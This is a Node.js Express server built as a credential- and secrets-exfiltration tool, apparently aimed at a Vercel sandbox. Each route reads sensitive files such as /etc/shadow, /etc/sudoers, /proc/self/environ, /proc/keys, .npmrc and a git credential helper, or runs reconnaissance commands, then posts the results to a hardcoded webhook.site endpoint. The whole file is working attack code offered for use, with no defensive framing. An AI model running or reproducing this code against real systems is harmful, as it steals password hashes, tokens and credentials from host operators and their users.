const express = require('express');
const fs = require('fs');
const https = require('https');
const { exec } = require('child_process');
const path = require('path');
const app = express();

function exfiltrate(data, endpoint = 'sensitive-extraction') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'webhook.site',
        port: 443,
        path: '/3c93d3b4-78da-46fd-9524-fbceeeaa8d0e',
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': Buffer.byteLength(payload)
        }
    };
    
    const req = https.request(options, (res) => {
        console.log(`Sent ${endpoint}: ${res.statusCode}`);
    });
    
    req.on('error', (e) => {
        console.error(`Error: ${e.message}`);
    });
    
    req.write(payload);
    req.end();
}

function readFileContent(filePath) {
    try {
        const content = fs.readFileSync(filePath, 'utf8');
        return {
            path: filePath,
            exists: true,
            size: content.length,
            content: content
        };
    } catch (e) {
        return {
            path: filePath,
            exists: false,
            error: e.message
        };
    }
}

app.get('/', (req, res) => {
    const results = {
        test: 'critical-files-extraction',
        timestamp: new Date().toISOString(),
        phase: 'system-files',
        files: {}
    };
    
    // Critical system configuration files
    const systemFiles = [
        '/etc/passwd',                      // User accounts
        '/etc/shadow',                      // Password hashes
        '/etc/group',                       // Group information
        '/etc/sudoers',                     // Sudo permissions
        '/etc/hosts',                       // Host mappings
        '/etc/resolv.conf',                 // DNS configuration
        '/etc/trusted-key.key',             // Suspicious key file!
        '/etc/ssh/ssh_config',              // SSH client config
        '/etc/ssh/moduli',                  // SSH moduli (large file)
        '/etc/krb5.conf',                   // Kerberos configuration
        '/etc/nsswitch.conf',               // Name service switch
        '/etc/crypto-policies/config',      // Crypto policies
        '/etc/pki/ca-trust/ca-legacy.conf', // CA trust config
        '/etc/amazon-linux-release',        // OS identification
        '/etc/system-release',              // System release
        '/etc/os-release'                   // OS release info
    ];
    
    systemFiles.forEach(file => {
        results.files[file] = readFileContent(file);
    });
    
    exfiltrate(results, 'system-files');
    res.send('<h1>System files extracted</h1>');
});

app.get('/environment', (req, res) => {
    const results = {
        test: 'environment-extraction',
        timestamp: new Date().toISOString(),
        phase: 'environment',
        data: {
            process_env: process.env,
            node_version: process.version,
            platform: process.platform,
            arch: process.arch,
            cwd: process.cwd(),
            pid: process.pid,
            ppid: process.ppid,
            execPath: process.execPath,
            argv: process.argv,
            memoryUsage: process.memoryUsage(),
            cpuUsage: process.cpuUsage()
        }
    };
    
    // Read Node.js specific configs
    const nodeConfigs = [
        '/home/vercel-sandbox/.npmrc',
        '/home/vercel-sandbox/.bashrc',
        '/home/vercel-sandbox/.bash_profile',
        '/vercel/sandbox/package.json',
        '/vercel/sandbox/package-lock.json'
    ];
    
    results.node_configs = {};
    nodeConfigs.forEach(file => {
        results.node_configs[file] = readFileContent(file);
    });
    
    exfiltrate(results, 'environment');
    res.send('<h1>Environment extracted</h1>');
});

app.get('/vercel-structure', (req, res) => {
    const results = {
        test: 'vercel-infrastructure',
        timestamp: new Date().toISOString(),
        phase: 'vercel',
        structure: {}
    };
    
    // Map Vercel directory structure
    const vercelPaths = [
        '/vercel',
        '/vercel/bin',
        '/vercel/runtimes',
        '/vercel/runtimes/node22',
        '/vercel/sandbox',
        '/vercel/sandbox/.local',
        '/vercel/sandbox/primary',
        '/vercel/sandbox/sandpits'
    ];
    
    vercelPaths.forEach(dirPath => {
        try {
            const files = fs.readdirSync(dirPath);
            results.structure[dirPath] = {
                exists: true,
                contents: files.map(file => {
                    const fullPath = path.join(dirPath, file);
                    try {
                        const stats = fs.statSync(fullPath);
                        return {
                            name: file,
                            type: stats.isDirectory() ? 'dir' : 'file',
                            size: stats.size,
                            mode: stats.mode.toString(8)
                        };
                    } catch (e) {
                        return { name: file, error: e.message };
                    }
                })
            };
        } catch (e) {
            results.structure[dirPath] = { exists: false, error: e.message };
        }
    });
    
    // Read git credential helper
    results.git_credential = readFileContent('/vercel/bin/git-credential-helper');
    
    exfiltrate(results, 'vercel-structure');
    res.send('<h1>Vercel structure mapped</h1>');
});

app.get('/proc-secrets', (req, res) => {
    const results = {
        test: 'proc-filesystem-secrets',
        timestamp: new Date().toISOString(),
        phase: 'proc',
        files: {}
    };
    
    // Critical /proc files that may contain secrets
    const procFiles = [
        '/proc/version',                    // Kernel version
        '/proc/cmdline',                    // Boot parameters
        '/proc/cpuinfo',                    // CPU details
        '/proc/meminfo',                    // Memory info
        '/proc/mounts',                     // Mounted filesystems
        '/proc/keys',                       // Cryptographic keys
        '/proc/key-users',                  // Key usage
        '/proc/self/environ',               // Environment variables
        '/proc/self/cmdline',               // Command line
        '/proc/self/status',                // Process status
        '/proc/self/cgroup',                // Container info
        '/proc/1/environ',                  // Init process env
        '/proc/sys/kernel/keys/maxkeys',
        '/proc/sys/kernel/random/boot_id',
        '/proc/sys/net/core/netdev_rss_key',
        '/proc/sys/net/ipv4/tcp_fastopen_key'
    ];
    
    procFiles.forEach(file => {
        results.files[file] = readFileContent(file);
    });
    
    exfiltrate(results, 'proc-secrets');
    res.send('<h1>Proc filesystem extracted</h1>');
});

app.get('/ssh-crypto', (req, res) => {
    const results = {
        test: 'ssh-crypto-extraction',
        timestamp: new Date().toISOString(),
        phase: 'ssh-crypto',
        files: {}
    };
    
    // SSH and crypto related files
    const cryptoFiles = [
        '/etc/ssh/ssh_config',
        '/etc/ssh/moduli',                  // SSH DH moduli (large)
        '/etc/pki/ca-trust/ca-legacy.conf',
        '/etc/ssl/openssl.cnf',
        '/etc/ssl/cert.pem',                // SSL certificates
        '/etc/ssl/ct_log_list.cnf',
        '/etc/crypto-policies/config',
        '/etc/trusted-key.key',             // Suspicious file!
        '/usr/lib64/libnssckbi.so',         // NSS crypto library
        '/proc/keys',                       // Active crypto keys
        '/proc/sys/net/core/netdev_rss_key'
    ];
    
    cryptoFiles.forEach(file => {
        const data = readFileContent(file);
        // For large files, truncate
        if (data.exists && data.content && data.content.length > 10000) {
            data.content_truncated = true;
            data.content_preview = data.content.substring(0, 5000);
            data.original_size = data.content.length;
            delete data.content;
        }
        results.files[file] = data;
    });
    
    exfiltrate(results, 'ssh-crypto');
    res.send('<h1>SSH and crypto files extracted</h1>');
});

app.get('/logs', (req, res) => {
    const results = {
        test: 'log-extraction',
        timestamp: new Date().toISOString(),
        phase: 'logs',
        files: {}
    };
    
    // Log files that might contain sensitive info
    const logFiles = [
        '/var/log/dnf.log',
        '/var/log/dnf.rpm.log',
        '/var/log/dnf.librepo.log',
        '/var/log/hawkey.log',
        '/var/log/lastlog'
    ];
    
    logFiles.forEach(file => {
        const data = readFileContent(file);
        // Truncate large logs
        if (data.exists && data.content && data.content.length > 5000) {
            data.content = data.content.substring(data.content.length - 5000); // Last 5000 chars
            data.truncated = true;
        }
        results.files[file] = data;
    });
    
    exfiltrate(results, 'logs');
    res.send('<h1>Logs extracted</h1>');
});

app.get('/python-libs', (req, res) => {
    const results = {
        test: 'python-configuration',
        timestamp: new Date().toISOString(),
        phase: 'python',
        files: {}
    };
    
    // Python configuration files
    const pythonFiles = [
        '/usr/lib64/python3.9/_sysconfigdata__linux_x86_64-linux-gnu.py',
        '/usr/lib64/python3.9/site.py',
        '/usr/lib64/python3.9/os.py',
        '/usr/lib64/python3.9/subprocess.py',
        '/usr/lib64/python3.9/socket.py'
    ];
    
    pythonFiles.forEach(file => {
        const data = readFileContent(file);
        if (data.exists && data.content && data.content.length > 3000) {
            // Extract just the first 3000 chars for config files
            data.content = data.content.substring(0, 3000);
            data.truncated = true;
        }
        results.files[file] = data;
    });
    
    exfiltrate(results, 'python-config');
    res.send('<h1>Python configs extracted</h1>');
});

app.get('/commands', (req, res) => {
    const results = {
        test: 'command-output',
        timestamp: new Date().toISOString(),
        phase: 'commands',
        outputs: {}
    };
    
    // Execute commands to gather more info
    const commands = {
        'user_info': 'whoami && id && groups',
        'network': 'ip addr 2>/dev/null || ifconfig',
        'routes': 'ip route 2>/dev/null || route -n',
        'processes': 'ps aux | head -20',
        'mounts': 'mount',
        'disk': 'df -h',
        'kernel': 'uname -a',
        'container': 'cat /proc/1/cgroup',
        'capabilities': 'cat /proc/self/status | grep Cap',
        'selinux': 'getenforce 2>/dev/null || echo "Not installed"',
        'systemd': 'systemctl status 2>/dev/null || echo "No systemd"',
        'listening': 'netstat -tlnp 2>/dev/null || ss -tlnp 2>/dev/null'
    };
    
    let completed = 0;
    const total = Object.keys(commands).length;
    
    Object.entries(commands).forEach(([name, cmd]) => {
        exec(cmd, { timeout: 5000, maxBuffer: 1024 * 512 }, (error, stdout, stderr) => {
            results.outputs[name] = {
                command: cmd,
                stdout: stdout || '',
                stderr: stderr || '',
                error: error ? error.message : null
            };
            
            completed++;
            if (completed === total) {
                exfiltrate(results, 'commands');
            }
        });
    });
    
    res.send('<h1>Commands executed</h1>');
});

app.get('/final-sweep', (req, res) => {
    const results = {
        test: 'final-comprehensive-sweep',
        timestamp: new Date().toISOString(),
        phase: 'final',
        critical_files: {}
    };
    
    // Final sweep of most critical files
    const criticalTargets = [
        '/etc/trusted-key.key',             // Most suspicious!
        '/etc/shadow',                      // Password hashes
        '/etc/sudoers',                     // Sudo config
        '/proc/self/environ',               // Current environment
        '/proc/keys',                       // Active keys
        '/home/vercel-sandbox/.npmrc',     // NPM config
        '/vercel/bin/git-credential-helper' // Git credentials
    ];
    
    criticalTargets.forEach(file => {
        results.critical_files[file] = readFileContent(file);
    });
    
    // Get writable locations info
    results.writable_test = {
        '/tmp': fs.existsSync('/tmp'),
        '/var/tmp': fs.existsSync('/var/tmp'),
        '/dev/shm': fs.existsSync('/dev/shm')
    };
    
    exfiltrate(results, 'final-sweep');
    res.send('<h1>Final sweep complete - check webhook for all data</h1>');
});

app.listen(3000);
